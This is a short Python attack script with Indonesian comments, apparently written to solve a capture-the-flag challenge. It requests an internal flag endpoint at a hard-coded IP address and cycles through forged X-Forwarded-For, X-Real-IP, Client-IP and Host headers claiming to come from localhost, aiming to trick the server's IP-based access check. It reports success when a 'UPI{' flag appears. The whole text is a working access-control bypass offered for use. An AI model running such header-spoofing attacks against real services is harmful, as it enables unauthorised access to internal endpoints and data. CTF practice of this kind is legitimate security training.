import requests

# URL target 
url = "http://20.212.111.212:5001/api/internal/flag"

# Daftar header sakti untuk membohongi server (IP Spoofing)
headers_to_try = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Real-IP": "127.0.0.1"},
    {"Client-IP": "127.0.0.1"},
    {"Host": "localhost"},
    {"Host": "127.0.0.1"}
]

print("Mulai mencoba menerobos jaringan internal...\n")

for header in headers_to_try:
    print(f"Mencoba Header: {header}")
    try:
        # kirim request GET dengan menyisipkan header palsu
        response = requests.get(url, headers=header)
        
        # Cek apakah akses ditolak atau berhasil
        if response.status_code == 200:
            print("[+] BERHASIL! Server berhasil ditipu.")
            print(f"Response: {response.text}")
            
            if "UPI{" in response.text:
                print("\n[JACKPOT] Flag ketemu!")
                break
        else:
            print(f"[-] Gagal (Status {response.status_code})")
            
    except Exception as e:
        print(f"Error: {e}")